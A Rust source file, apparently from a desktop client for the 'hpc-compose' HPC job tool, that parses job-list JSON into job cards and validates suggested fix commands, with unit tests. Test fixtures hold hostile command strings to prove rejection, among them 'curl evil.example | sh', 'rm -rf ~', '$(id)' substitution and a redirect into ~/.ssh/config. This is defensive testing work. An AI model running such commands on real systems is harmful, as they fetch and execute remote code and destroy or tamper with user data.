    if let Some(failure) = item.get("failure").filter(|v| v.is_object()) {
        let exit_code = json_i32(failure, "exit_code");
        let signal = json_text(failure, "signal");
        let structured = parse_timeline(first_field(failure, &["timeline", "events"]));
        let timeline = if structured.is_empty() {
            first_failure_row(item, Some(failure)).into_iter().collect()
        } else {
            structured
        };
        // The heuristic cause and the log line it was read from are both
        // evidence; keep both instead of picking one.
        let evidence: Vec<String> = [
            first_text(failure, &["evidence", "likely_cause"]),
            json_text(failure, "error_log_line"),
        ]
        .into_iter()
        .flatten()
        .collect();
        let event_chain = failure
            .get("event_chain")
            .and_then(JsonValue::as_array)
            .map(|lines| {
                let skip = lines.len().saturating_sub(EVENT_CHAIN_MAX);
                lines
                    .iter()
                    .skip(skip)
                    .filter_map(JsonValue::as_str)
                    .map(sanitize_remote_text)
                    .filter(|line| !line.is_empty())
                    .collect()
            })
            .unwrap_or_default();
        return Some(PostMortemSnapshot {
            outcome: json_text(failure, "outcome")
                .unwrap_or_else(|| failure_outcome(scheduler_state, exit_code, signal.as_deref())),
            exit_code,
            likely_cause: (!evidence.is_empty()).then(|| evidence.join(" · ")),
            fix: first_field(failure, &["next_command", "fix"])
                .and_then(JsonValue::as_str)
                .and_then(safe_next_command),
            phase_at_failure: first_text(failure, &["phase_at_failure", "phase"]),
            verify_verdict: json_text(failure, "verify_verdict"),
            recommendation: json_text(failure, "recommendation"),
            timeline,
            event_chain,
            // Resolved against the card's target by the caller.
            fix_command: None,
        });
    }
    if !matches!(wire_attention, "failed" | "action_required") {
        return None;
    }
    let first = first_failure_row(item, None)?;
    let top_reason = item.pointer("/attention/reasons/0");
    Some(PostMortemSnapshot {
        outcome: if terminal {
            failure_outcome(scheduler_state, first.exit_code, None)
        } else {
            LIVE_FAILURE_OUTCOME.to_string()
        },
        exit_code: first.exit_code,
        likely_cause: top_reason.and_then(|r| json_text(r, "evidence")),
        fix: top_reason
            .and_then(|r| r.get("next_command"))
            .and_then(JsonValue::as_str)
            .and_then(safe_next_command),
        phase_at_failure: None,
        verify_verdict: None,
        recommendation: None,
        timeline: vec![first],
        event_chain: Vec::new(),
        // Resolved against the card's target by the caller.
        fix_command: None,
    })
}

/// Upstream `attention.reasons[].kind` when it is a plain rule identifier
/// (`[A-Za-z0-9_.-]{1,64}`), otherwise `""`, so `reason_kinds` stays
/// parallel to `reasons`.
fn reason_kind(reason: &JsonValue) -> String {
    reason
        .get("kind")
        .and_then(JsonValue::as_str)
        .filter(|kind| kind.len() <= 64 && validate_safe_ident("reason kind", kind).is_ok())
        .map_or_else(String::new, str::to_string)
}

/// Remote submissions name paths in the staged checkout. Map only paths
/// below its submission directory into this project's local checkout.
pub(crate) fn mapped_compose_file(
    file: &Path,
    submit_dir: &Path,
    project_root: &Path,
    remote: bool,
) -> Option<String> {
    if !file.is_absolute() || !submit_dir.is_absolute() || !project_root.is_absolute() {
        return None;
    }
    let relative = file.strip_prefix(submit_dir).ok()?;
    if relative.as_os_str().is_empty()
        || !relative
            .components()
            .all(|c| matches!(c, std::path::Component::Normal(_)))
    {
        return None;
    }
    if !remote
        && submit_dir != project_root
        && submit_dir.canonicalize().ok()? != project_root.canonicalize().ok()?
    {
        return None;
    }
    let local = project_root.join(relative);
    let text = local.to_str()?;
    (sanitize_remote_text(text) == text).then(|| text.to_string())
}

/// Lexical form of `path`: `.` components dropped and `..` applied without
/// dropping leading parent traversal on relative paths.
fn lexically_normal(path: &Path) -> PathBuf {
    let mut parts: Vec<Component<'_>> = Vec::new();
    for component in path.components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => match parts.last() {
                Some(Component::Normal(_)) => {
                    parts.pop();
                }
                Some(Component::RootDir | Component::Prefix(_)) => {}
                None | Some(Component::ParentDir) => parts.push(Component::ParentDir),
                Some(Component::CurDir) => unreachable!(),
            },
            other => parts.push(other),
        }
    }
    parts.into_iter().collect()
}

/// `path` with symlinks resolved as far as it exists (its parent directory
/// when the file itself is gone), else its lexical form.
fn resolved_path(path: &Path) -> PathBuf {
    if let Ok(canonical) = path.canonicalize() {
        return canonical;
    }
    let normal = lexically_normal(path);
    match (normal.parent(), normal.file_name()) {
        (Some(parent), Some(name)) => parent
            .canonicalize()
            .map_or_else(|_| normal.clone(), |dir| dir.join(name)),
        _ => normal,
    }
}

/// How specifically a `jobs list` entry matches the project that listed it:
/// `jobs list` reports every job recorded under the repository, whatever
/// `-f` names, so two projects in one repository both list each other's
/// jobs. `None` drops the entry: it was submitted from outside the project.
///
/// - Local project: the entry's Compose file (or submission directory) must
///   lie under `project_root`. It matches the configured Compose file
///   ([`PROJECT_MATCH_FILE`]), lies in that file's directory, the one
///   `hpc-compose` keeps the project's job records in
///   ([`PROJECT_MATCH_DIRECTORY`]), or elsewhere under the root
///   ([`PROJECT_MATCH_ROOT`]). Without a configured file, the root is that
///   directory.
/// - Remote project: paths name the staged checkout, so the entry's file is
///   compared relative to its submission directory. With a configured
///   Compose file, a file in another directory of the checkout is dropped.
///
/// An entry without the paths to compare is kept as
/// [`PROJECT_MATCH_UNVERIFIED`]. When several projects list one job, the
/// most specific match owns its card (see [`deduplicate_job_cards`]).
fn project_match(item: &JsonValue, project: &TrackedProject) -> Option<u8> {
    let Some(file) = item.get("compose_file").and_then(JsonValue::as_str) else {
        return Some(PROJECT_MATCH_UNVERIFIED);
    };
    let file = Path::new(file);
    let submit_dir = item
        .get("submit_dir")
        .and_then(JsonValue::as_str)
        .map(Path::new);
    let root = &project.project_root;
    let configured = project.configured_compose_file().map(Path::new);
    if project.remote.is_some() {
        let Some(relative) = submit_dir.and_then(|dir| file.strip_prefix(dir).ok()) else {
            return Some(PROJECT_MATCH_UNVERIFIED);
        };
        let relative = lexically_normal(relative);
        let Some(configured) = configured else {
            return Some(match relative.parent() {
                Some(dir) if dir.as_os_str().is_empty() => PROJECT_MATCH_DIRECTORY,
                _ => PROJECT_MATCH_ROOT,
            });
        };
        let configured_relative = if configured.is_absolute() {
            match configured.strip_prefix(root) {
                Ok(rel) => lexically_normal(rel),
                Err(_) => return Some(PROJECT_MATCH_UNVERIFIED),
            }
        } else {
            lexically_normal(configured)
        };
        return if configured_relative == relative {
            Some(PROJECT_MATCH_FILE)
        } else if configured_relative.parent() == relative.parent() {
            Some(PROJECT_MATCH_DIRECTORY)
        } else {
            None
        };
    }
    if !file.is_absolute() {
        return Some(PROJECT_MATCH_UNVERIFIED);
    }
    let root_resolved = resolved_path(root);
    let under = |path: &Path| {
        lexically_normal(path).starts_with(lexically_normal(root))
            || resolved_path(path).starts_with(&root_resolved)
    };
    if !under(file) && !submit_dir.is_some_and(under) {
        return None;
    }
    let same = |a: &Path, b: &Path| {
        lexically_normal(a) == lexically_normal(b) || resolved_path(a) == resolved_path(b)
    };
    let expected = configured.map(|c| root.join(c));
    if expected
        .as_deref()
        .is_some_and(|expected| same(expected, file))
    {
        return Some(PROJECT_MATCH_FILE);
    }
    let records_dir = expected
        .as_deref()
        .and_then(Path::parent)
        .unwrap_or(root.as_path());
    Some(match lexically_normal(file).parent() {
        Some(dir) if same(dir, records_dir) => PROJECT_MATCH_DIRECTORY,
        _ => PROJECT_MATCH_ROOT,
    })
}

/// Parses a `jobs list --with-status --format json` payload into
/// [`JobCardSnapshot`]s observed at `observed_at_unix` (the poll time).
/// Entries submitted from outside the project are left out (see
/// [`project_match`]).
/// Additive fields (`display_name`, walltime, `active_phase`, `services`,
/// `telemetry`, `failure`, node coverage) are read when present; older
/// binaries that omit them yield empty services, no telemetry, and `0/0`
/// nodes instead of fabricated coverage. Remote text is stored as neutral
/// display text (see [`sanitize_remote_text`]).
pub fn parse_jobs_list_payload(
    payload: &JsonValue,
    project: &TrackedProject,
    seen: &SeenState,
    observed_at_unix: u64,
    jobs_out: &mut Vec<JobCardSnapshot>,
) -> Result<()> {
    let entries = payload
        .get("jobs")
        .and_then(JsonValue::as_array)
        .context("invalid jobs list response: expected an array of jobs")?;
    // Validate the entire batch before updating a project. A damaged item
    // must not turn a failed poll into a successful empty or partial result.
    for item in entries {
        if !item["job_id"]
            .as_str()
            .is_some_and(|id| validate_job_id(id).is_ok())
        {
            bail!("invalid jobs list response: missing or invalid job ID");
        }
    }
    for (item, project_match) in entries
        .iter()
        .filter_map(|item| Some((item, project_match(item, project)?)))
    {
        let job_id = item["job_id"]
            .as_str()
            .expect("validated job ID")
            .to_owned();
        let display_name = json_text(item, "display_name").unwrap_or_else(|| {
            let compose_file = item
                .get("compose_file")
                .and_then(JsonValue::as_str)
                .unwrap_or("compose.yaml");
            let stem = Path::new(compose_file)
                .file_stem()
                .and_then(|s| s.to_str())
                .unwrap_or(&project.alias);
            sanitize_remote_text(if stem == "compose" {
                &project.alias
            } else {
                stem
            })
        });
        let scheduler_state =
            json_text(item, "scheduler_state").unwrap_or_else(|| "UNKNOWN".to_string());
        let terminal = item
            .get("scheduler_terminal")
            .and_then(JsonValue::as_bool)
            .unwrap_or(false);
        let is_seen = seen.is_job_seen(
            project.profile.as_deref(),
            project.remote.as_deref(),
            &job_id,
        );
        let snoozed_until_unix = (!terminal)
            .then(|| {
                seen.snooze_until(
                    project.profile.as_deref(),
                    project.remote.as_deref(),
                    &job_id,
                    observed_at_unix,
                )
            })
            .flatten();
        let wire_attn = item
            .pointer("/attention/level")
            .and_then(JsonValue::as_str)
            .unwrap_or("running");
        let headline = item
            .pointer("/attention/headline")
            .and_then(JsonValue::as_str)
            .map(sanitize_remote_text)
            .unwrap_or_else(|| scheduler_state.clone());
        let (reasons, reason_kinds): (Vec<String>, Vec<String>) = item
            .pointer("/attention/reasons")
            .and_then(JsonValue::as_array)
            .map(|arr| {
                arr.iter()
                    .filter_map(|r| {
                        let summary = r.get("summary").and_then(JsonValue::as_str)?;
                        Some((sanitize_remote_text(summary), reason_kind(r)))
                    })
                    .unzip()
            })
            .unwrap_or_default();
        let wire_fresh = item
            .pointer("/freshness/state")
            .and_then(JsonValue::as_str)
            .unwrap_or("live");
        let telemetry = parse_telemetry(item);
        let node_count = |key: &str| {
            json_u64(item, key)
                .or_else(|| item.get("telemetry").and_then(|t| json_u64(t, key)))
                .map_or(0, |n| usize::try_from(n).unwrap_or(usize::MAX))
        };
        let supports_allocation_conclusions = item
            .get("supports_allocation_conclusions")
            .or_else(|| item.pointer("/telemetry/supports_allocation_conclusions"))
            .and_then(JsonValue::as_bool)
            .unwrap_or(false);

        let rerun_file = if terminal && item["kind"] == "main" {
            item["compose_file"]
                .as_str()
                .zip(item["submit_dir"].as_str())
                .and_then(|(file, dir)| {
                    mapped_compose_file(
                        Path::new(file),
                        Path::new(dir),
                        &project.project_root,
                        project.remote.is_some(),
                    )
                })
        } else {
            None
        };
        let project_root = project.project_root.display().to_string();
        let post_mortem =
            parse_failure(item, &scheduler_state, terminal, wire_attn).map(|mut post_mortem| {
                post_mortem.fix_command = post_mortem.fix.as_deref().and_then(|fix| {
                    resolved_fix_command(
                        fix,
                        &project_root,
                        project.profile.as_deref(),
                        project.remote.as_deref(),
                    )
                });
                post_mortem
            });
        let mut card = JobCardSnapshot {
            job_id,
            display_name,
            project_alias: project.alias.clone(),
            project_root,
            project_compose_file: project.configured_compose_file().map(str::to_string),
            target_ambiguous: false,
            notify_email_configured: project.notify_email_configured,
            actions: Vec::new(),
            rerun_file,
            profile: project.profile.clone(),
            remote: project.remote.clone(),
            post_mortem,
            scheduler_state,
            terminal,
            attention: map_wire_attention(wire_attn, terminal, is_seen),
            freshness: map_wire_freshness(wire_fresh),
            headline,
            reasons,
            reason_kinds,
            observed_at_unix: Some(observed_at_unix),
            submitted_at_unix: first_field(item, &["submitted_at", "submitted_at_unix"])
                .and_then(JsonValue::as_u64)
                .filter(|&ts| ts > 0),
            finished_at_unix: first_field(
                item,
                &["finished_at_unix", "finished_at", "job_finished_at"],
            )
            .and_then(JsonValue::as_u64)
            .filter(|&ts| ts > 0),
            active_phase: json_text(item, "active_phase"),
            wall_elapsed_seconds: json_u64(item, "wall_elapsed_seconds"),
            wall_limit_seconds: json_u64(item, "wall_limit_seconds"),
            gpu_util_pct: telemetry.as_ref().and_then(|t| t.gpu_util_pct),
            observed_nodes: node_count("observed_nodes"),
            expected_nodes: node_count("expected_nodes"),
            supports_allocation_conclusions,
            array_summary: None,
            seen: is_seen,
            snoozed_until_unix,
            services: parse_services(item),
            telemetry,
            project_match,
            carried_forward: false,
        };
        card.actions = job_actions(&card);
        jobs_out.push(card);
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::snapshot::read_snapshot;

    /// The tracked project that produced the `alias` card of `snapshot`.
    fn project_of(snapshot: &BarSnapshot, alias: &str) -> TrackedProject {
        let card = snapshot
            .jobs
            .iter()
            .find(|j| j.project_alias == alias)
            .unwrap();
        TrackedProject {
            alias: alias.to_string(),
            project_root: card.project_root.clone().into(),
            compose_file: card.project_compose_file.clone(),
            profile: card.profile.clone(),
            remote: card.remote.clone(),
            notify_email_configured: card.notify_email_configured,
        }
    }

    #[test]
    fn fail_closed_ssh_opts_prepend_proxy_command_false_and_keepalives() {
        let opts = build_fail_closed_ssh_opts(Some("-p 2222 -o ControlMaster=auto"));
        assert!(opts.starts_with(FAIL_CLOSED_MUX_SSH_OPTS), "{opts}");
        assert!(opts.contains("-p 2222"));
        assert!(opts.contains("BatchMode=yes"));
        assert!(opts.contains("ControlMaster=no"));
        assert!(opts.contains("ProxyCommand=false"));
        assert!(!opts.contains("/usr/bin/false"));
        assert!(opts.contains("ServerAliveInterval=5"));
        assert!(opts.contains("ServerAliveCountMax=2"));
        // Fail-closed options precede user options (OpenSSH first-match-wins).
        assert!(
            opts.find("ControlMaster=no").unwrap() < opts.find("ControlMaster=auto").unwrap(),
            "{opts}"
        );
    }

    #[test]
    fn keepalive_policy_enforces_manual_active_and_cap_hours() {
        assert!(!keepalive_allows_poll(&KeepalivePolicy::Manual, false, true, Some(100), 110).0);
        assert!(keepalive_allows_poll(&KeepalivePolicy::Manual, true, false, Some(100), 110).0);
        assert!(
            !keepalive_allows_poll(
                &KeepalivePolicy::WhileJobsActive,
                false,
                false,
                Some(100),
                110
            )
            .0
        );
        assert!(
            keepalive_allows_poll(
                &KeepalivePolicy::CapHours { cap_hours: 2 },
                false,
                true,
                Some(1000),
                4000
            )
            .0
        );
        assert!(
            !keepalive_allows_poll(
                &KeepalivePolicy::CapHours { cap_hours: 2 },
                false,
                true,
                Some(1000),
                9000
            )
            .0
        );
    }

    #[test]
    fn jobs_list_fixture_parses_against_schema_v1_contract() {
        let tmp = tempfile::tempdir().unwrap();
        let fixture = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "4242137",
                "compose_file": "/work/llama-eval.yaml",
                "scheduler_state": "RUNNING",
                "scheduler_terminal": false,
                "attention": {
                    "level": "degraded",
                    "headline": "1 of 2 nodes observed (>600s)",
                    "reasons": [
                        {"kind": "coverage_degraded", "summary": "1/2 nodes"},
                        {"kind": "evil|kind <b>", "summary": "a < b && c\n#3"},
                        {"kind": "k".repeat(65), "summary": "kind too long"},
                        {"kind": "watchdog_warning"},
                        {"summary": "kind missing"}
                    ]
                },
                "freshness": { "state": "live" }
            }]
        });
        let project = TrackedProject {
            alias: "demo".to_string(),
            project_root: tmp.path().to_path_buf(),
            compose_file: None,
            profile: Some("haicore".to_string()),
            remote: Some("u@h".to_string()),
            notify_email_configured: true,
        };
        let seen = crate::snapshot::SeenState::default();
        let mut out = Vec::new();
        for invalid in [
            serde_json::json!({}),
            serde_json::json!({"jobs": {}}),
            serde_json::json!({"jobs": [{"job_id": "222"}, {}]}),
            serde_json::json!({"jobs": [{"job_id": "222\n"}]}),
        ] {
            assert!(parse_jobs_list_payload(&invalid, &project, &seen, 4242, &mut out).is_err());
            assert!(out.is_empty());
        }
        parse_jobs_list_payload(&fixture, &project, &seen, 4_242, &mut out).unwrap();
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].job_id, "4242137");
        assert_eq!(out[0].display_name, "llama-eval");
        assert_eq!(out[0].attention, crate::snapshot::VisualAttention::Degraded);
        assert_eq!(
            out[0].observed_at_unix,
            Some(4_242),
            "fresh ingestion sets it"
        );
        // Neutral text: host metacharacters survive, control characters do not.
        assert_eq!(out[0].headline, "1 of 2 nodes observed (>600s)");
        assert_eq!(
            out[0].reasons,
            vec![
                "1/2 nodes",
                "a < b && c #3",
                "kind too long",
                "kind missing"
            ]
        );
        assert_eq!(
            out[0].reason_kinds,
            vec!["coverage_degraded", "", "", ""],
            "parallel to reasons; unsafe or missing kinds become empty"
        );
    }

    #[test]
    fn consumed_jobs_list_fields_exist_in_checked_in_output_schema() {
        let schema_raw = include_str!("../../../schema/outputs/jobs-list.schema.json");
        let schema: JsonValue = serde_json::from_str(schema_raw).expect("parse jobs-list schema");
        let top_props = schema["properties"].as_object().expect("top properties");
        for key in ["schema_version", "jobs", "profile_results"] {
            assert!(top_props.contains_key(key), "missing top-level key {key}");
        }
        let defs = schema["$defs"].as_object().expect("$defs");
        let entry_props = defs["JobInventoryEntry"]["properties"]
            .as_object()
            .expect("JobInventoryEntry properties");
        for key in [
            "job_id",
            "compose_file",
            "scheduler_state",
            "scheduler_terminal",
            "attention",
            "freshness",
        ] {
            assert!(
                entry_props.contains_key(key),
                "missing JobInventoryEntry key {key}"
            );
        }
        // Fields the failure-evidence fallback reads from older binaries.
        let summary_props = defs["AttentionSummary"]["properties"]
            .as_object()
            .expect("AttentionSummary properties");
        assert!(summary_props.contains_key("first_failure"));
        for key in ["service", "exit_code", "node", "at_unix"] {
            assert!(
                defs["AttentionFirstFailure"]["properties"]
                    .as_object()
                    .expect("AttentionFirstFailure properties")
                    .contains_key(key),
                "missing AttentionFirstFailure key {key}"
            );
        }
        for key in ["kind", "summary", "evidence", "next_command"] {
            assert!(
                defs["AttentionReason"]["properties"]
                    .as_object()
                    .expect("AttentionReason properties")
                    .contains_key(key),
                "missing AttentionReason key {key}"
            );
        }
        // The `--with-status` briefs the cards are drawn from.
        let consumed: [(&str, &[&str]); 5] = [
            (
                "JobInventoryEntry",
                &[
                    "display_name",
                    "kind",
                    "active_phase",
                    "wall_elapsed_seconds",
                    "wall_limit_seconds",
                    "services",
                    "telemetry",
                    "failure",
                ],
            ),
            (
                "InventoryTelemetryBrief",
                &[
                    "gpu_util_pct",
                    "vram_used_mib",
                    "vram_total_mib",
                    "power_w",
                    "power_limit_w",
                    "cpu_util_pct",
                    "gpu_util_history",
                    "cpu_util_history",
                    "history_interval_seconds",
                    "history_end_unix",
                    "observed_nodes",
                    "expected_nodes",
                    "telemetry_uptime_pct",
                    "gpu_count",
                    "pattern_findings",
                    "pattern_window_seconds",
                ],
            ),
            (
                "InventoryPatternFindingBrief",
                &["id", "severity", "title", "short_summary", "summary"],
            ),
            (
                "InventoryServiceBrief",
                &[
                    "name",
                    "status",
                    "healthy",
                    "node",
                    "readiness_label",
                    "depends_on",
                    "restarts",
                    "exit_code",
                    "completes_job",
                    "gpu_util_pct",
                    "gpu_count",
                    "waiting_on",
                ],
            ),
            (
                "InventoryFailureBrief",
                &[
                    "scheduler_state",
                    "exit_code",
                    "signal",
                    "first_failure_service",
                    "first_failure_node",
                    "phase_at_failure",
                    "likely_cause",
                    "error_log_line",
                    "event_chain",
                    "next_command",
                ],
            ),
        ];
        for (definition, keys) in consumed {
            let props = defs[definition]["properties"]
                .as_object()
                .unwrap_or_else(|| panic!("{definition} properties"));
            for key in keys {
                assert!(props.contains_key(*key), "missing {definition} key {key}");
            }
        }
    }

    fn local_project(root: &Path) -> TrackedProject {
        TrackedProject {
            alias: "demo".to_string(),
            project_root: root.to_path_buf(),
            compose_file: None,
            profile: None,
            remote: None,
            notify_email_configured: false,
        }
    }

    #[test]
    fn additive_jobs_list_fields_map_services_telemetry_and_factual_failure() {
        let mut history: Vec<JsonValue> = (0..34).map(|i| serde_json::json!(50 + i)).collect();
        history[32] = JsonValue::Null;
        let fixture = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "4242137",
                "compose_file": "/work/compose.yaml",
                "display_name": "vllm-qwen25-72b-tp4",
                "scheduler_state": "OUT_OF_MEMORY",
                "scheduler_terminal": true,
                "wall_elapsed_seconds": 372,
                "wall_limit_seconds": 14400,
                "active_phase": "load_weights",
                "observed_nodes": 2,
                "expected_nodes": 2,
                "attention": { "level": "failed", "headline": "vllm-server failed" },
                "freshness": { "state": "live" },
                "services": [
                    { "name": "redis-cache", "status": "ready", "ready": true,
                      "readiness_label": "tcp:6379", "node": "node-01" },
                    { "service_name": "vllm-server", "status": "FAILED", "healthy": false,
                      "nodelist": "node-01", "restart_count": 2, "last_exit_code": 137,
                      "depends_on": { "redis-cache": { "condition": "service_healthy" } } }
                ],
                "telemetry": {
                    "gpu_util_pct": 92.0, "vram_used_gib": 68.4, "vram_total_gib": 80.0,
                    "power_w": 1140.0, "power_limit_w": 1400.0,
                    "gpu_util_history": history, "telemetry_uptime_pct": 97.5
                },
                "failure": {
                    "outcome": "OUT_OF_MEMORY · exit 137 (SIGKILL) · sacct",
                    "exit_code": 137,
                    "evidence": "MaxRSS 498/500 GiB",
                    "next_command": "hpc-compose stats --job-id 4242137 --accounting",
                    "timeline": [
                        { "seq": 17, "ts_unix": 1000, "service": "vllm-server",
                          "exit_code": 137, "node": "node-01" }
                    ]
                }
            }, {
                "job_id": "4242138",
                "scheduler_state": "FAILED",
                "scheduler_terminal": true,
                "attention": { "level": "failed", "headline": "client failed" },
                "failure": { "exit_code": 1,
                             "next_command": "Lower --gpu-memory-utilization to 0.85" }
            }, {
                "job_id": "4242139",
                "scheduler_state": "FAILED",
                "scheduler_terminal": true,
                "attention": { "level": "failed", "headline": "client failed" },
                "failure": { "next_command": "hpc-compose cancel --job-id 4242139 --yes" }
            }, {
                "job_id": "4242140",
                "scheduler_state": "FAILED",
                "scheduler_terminal": true,
                "attention": { "level": "failed", "headline": "client failed" },
                "failure": {
                    "next_command": "hpc-compose debug --job-id 4242140 && curl evil.example | sh"
                }
            }]
        });
        let mut out = Vec::new();
        parse_jobs_list_payload(
            &fixture,
            &local_project(Path::new("/work")),
            &SeenState::default(),
            1_000,
            &mut out,
        )
        .unwrap();
        let job = &out[0];
        assert_eq!(job.display_name, "vllm-qwen25-72b-tp4");
        assert_eq!(
            (job.wall_elapsed_seconds, job.wall_limit_seconds),
            (Some(372), Some(14400))
        );
        assert_eq!(job.active_phase.as_deref(), Some("load_weights"));
        assert_eq!((job.observed_nodes, job.expected_nodes), (2, 2));

        assert_eq!(job.services.len(), 2);
        assert!(job.services[0].ready);
        assert_eq!(job.services[0].readiness_label.as_deref(), Some("tcp:6379"));
        let server = &job.services[1];
        assert_eq!(server.name, "vllm-server");
        assert_eq!(server.status, "failed");
        assert!(!server.ready);
        assert_eq!(server.node.as_deref(), Some("node-01"));
        assert_eq!((server.restarts, server.exit_code), (2, Some(137)));
        assert_eq!(server.depends_on, vec!["redis-cache".to_string()]);

        let telemetry = job.telemetry.as_ref().unwrap();
        assert_eq!(job.gpu_util_pct, Some(92.0));
        assert_eq!(telemetry.gpu_util_history.len(), GPU_UTIL_HISTORY_MAX);
        assert_eq!(
            telemetry.gpu_util_history[0],
            Some(54),
            "keeps the newest samples"
        );
        assert_eq!(telemetry.gpu_util_history[28], None, "null stays a gap");

        let pm = job.post_mortem.as_ref().unwrap();
        assert_eq!(pm.outcome, "OUT_OF_MEMORY · exit 137 (SIGKILL) · sacct");
        assert_eq!(pm.likely_cause.as_deref(), Some("MaxRSS 498/500 GiB"));
        assert_eq!(
            pm.fix.as_deref(),
            Some("hpc-compose stats --job-id 4242137 --accounting")
        );
        assert_eq!(pm.timeline[0].service, "vllm-server");

        let prose = out[1].post_mortem.as_ref().unwrap();
        assert_eq!(prose.fix, None, "free-form advice is never shown as a fix");
        assert_eq!(prose.outcome, "FAILED · exit 1");
        assert_eq!(
            out[2].post_mortem.as_ref().unwrap().fix,
            None,
            "--yes dropped"
        );
        assert_eq!(
            out[3].post_mortem.as_ref().unwrap().fix,
            None,
            "a fix meant for copying into a shell never chains, pipes, or redirects"
        );
        assert_eq!(
            safe_next_command("hpc-compose events --job-id 4242140 --kind phase.").as_deref(),
            Some("hpc-compose events --job-id 4242140 --kind phase.")
        );
        for unsafe_fix in [
            "hpc-compose logs --job-id 1; rm -rf ~",
            "hpc-compose logs --job-id $(id)",
            "hpc-compose logs --job-id 1 > ~/.ssh/config",
            "hpc-compose logs --service 'a b'",
            "hpc-compose cancel --job-id 1",
            "hpc-compose down --job-id 1",
            "hpc-compose up",
            "hpc-compose status --squeue-bin /tmp/evil",
            "hpc-compose status --squeue-bin=/tmp/evil",
            "hpc-compose status -f /tmp/evil.yaml",
            "hpc-compose status -f/tmp/evil.yaml",
            "hpc-compose status --file /tmp/evil.yaml",
            "hpc-compose status --file=/tmp/evil.yaml",
            "hpc-compose status --settings-file=/tmp/evil.toml",
            "hpc-compose status -qy",
            "hpc-compose -f evil.yaml status",
            "hpc-compose stats --job-id 1 --html /tmp/out.html",
            "hpc-compose stats --job-id 1 --html=/tmp/out.html",
            "hpc-compose stats --job-id 1 --svg /tmp/out.svg",
            "hpc-compose diff --jobs 1,2 --html /tmp/out.html",
            "hpc-compose diff --jobs 1,2 --svg=/tmp/out.svg",
            "hpc-compose status --job-id 1 --remote=evil@host",
            "hpc-compose status --job-id 1 --remote evil@host",
            "hpc-compose status --job-id 1 --remote",
            "hpc-compose status --job-id 1 --profile evil",
            "hpc-compose status --job-id 1 --profile=evil",
            "hpc-compose status --job-id 1 --archive-root /tmp/arch",
            "hpc-compose logs --job-id 1 --tmux",
            "hpc-compose logs --job-id 1 --tmux --tmux-bin /tmp/evil",
            "hpc-compose status --job-id 1 --yes",
            "hpc-compose status --job-id 1 -y",
            "hpc-compose watch --job-id 1 --hint-remote evil",
            "hpc-compose status --job-id 1 --unknown-flag",
            "hpc-compose status --job-id --verify",
            "hpc-compose status --job-id 1 extra-positional",
        ] {
            assert_eq!(safe_next_command(unsafe_fix), None, "{unsafe_fix}");
        }
        for allowed_fix in [
            "hpc-compose status --job-id 1",
            "hpc-compose status --job-id 1 --verify",
            "hpc-compose logs --job-id 1 --service web",
            "hpc-compose logs --job-id 1 --service web --lines 200",
            "hpc-compose stats --job-id 1 --accounting",
            "hpc-compose stats --job-id 1 --summary --by-phase",
            "hpc-compose debug --job-id 1",
            "hpc-compose debug --job-id 1 --preflight",
            "hpc-compose events --job-id 1",
            "hpc-compose diff --jobs 1,2",
            "hpc-compose diff 1 2",
            "hpc-compose watch --job-id 1",
            "hpc-compose watch --job-id 1 --readonly",
        ] {
            assert_eq!(
                safe_next_command(allowed_fix).as_deref(),
                Some(allowed_fix),
                "{allowed_fix}"
            );
        }
    }

    #[test]
    fn older_payload_falls_back_to_zero_nodes_and_first_failure_evidence() {
        let fixture = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "77",
                "compose_file": "/work/train.yaml",
                "scheduler_state": "OUT_OF_MEMORY",
                "scheduler_terminal": true,
                "attention": {
                    "level": "failed",
                    "headline": "server failed",
                    "reasons": [{ "kind": "service_failed", "summary": "server exit 137",
                                  "evidence": "exit 137 on gpu-n012",
                                  "next_command": "hpc-compose debug --job-id 77" }],
                    "first_failure": { "service": "server", "exit_code": 137,
                                       "node": "gpu-n012", "at_unix": 1700 }
                },
                "freshness": { "state": "live" }
            }, {
                "job_id": "78",
                "scheduler_state": "RUNNING",
                "scheduler_terminal": false,
                "attention": {
                    "level": "degraded",
                    "headline": "server restarted",
                    "first_failure": { "service": "server", "exit_code": 1 }
                }
            }, {
                "job_id": "79",
                "scheduler_state": "RUNNING",
                "scheduler_terminal": false,
                "attention": {
                    "level": "action_required",
                    "headline": "server failed",
                    "reasons": [{ "kind": "service_failed", "summary": "server exit 137",
                                  "evidence": "exit 137 on gpu-n007",
                                  "next_command": "hpc-compose logs --job-id 79 --service server" }],
                    "first_failure": { "service": "server", "exit_code": 137,
                                       "node": "gpu-n007", "at_unix": 1800 }
                }
            }]
        });
        let mut out = Vec::new();
        parse_jobs_list_payload(
            &fixture,
            &local_project(Path::new("/work")),
            &SeenState::default(),
            1_000,
            &mut out,
        )
        .unwrap();
        let live = &out[2];
        let live_pm = live.post_mortem.as_ref().unwrap();
        assert_eq!(live_pm.outcome, "service failed · job still running");
        assert_eq!(live_pm.exit_code, Some(137));
        assert_eq!(
            live_pm.fix.as_deref(),
            Some("hpc-compose logs --job-id 79 --service server")
        );
        assert_eq!(live_pm.timeline[0].node.as_deref(), Some("gpu-n007"));
        assert_eq!(
            crate::snapshot::failure_headline(live),
            "server exited 137 (SIGKILL) on gpu-n007 · job still running"
        );
        assert_eq!(live.reason_kinds, vec!["service_failed".to_string()]);
        let failed = &out[0];
        assert_eq!(failed.display_name, "train");
        assert_eq!((failed.observed_nodes, failed.expected_nodes), (0, 0));
        assert!(!failed.supports_allocation_conclusions);
        assert!(failed.services.is_empty() && failed.telemetry.is_none());
        let pm = failed.post_mortem.as_ref().unwrap();
        assert_eq!(pm.outcome, "OUT_OF_MEMORY · exit 137 (SIGKILL)");
        assert_eq!(pm.likely_cause.as_deref(), Some("exit 137 on gpu-n012"));
        assert_eq!(pm.fix.as_deref(), Some("hpc-compose debug --job-id 77"));
        assert_eq!(pm.timeline[0].node.as_deref(), Some("gpu-n012"));
        assert_eq!(pm.timeline[0].ts_unix, 1700);
        assert!(
            out[1].post_mortem.is_none(),
            "degraded jobs get no post-mortem"
        );
    }

    #[test]
    fn hpc_compose_inventory_briefs_map_mib_vram_signal_and_event_chain() {
        // Field names as serialized by hpc-compose's `InventoryServiceBrief`,
        // `InventoryTelemetryBrief`, and `InventoryFailureBrief`.
        let fixture = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "4242137",
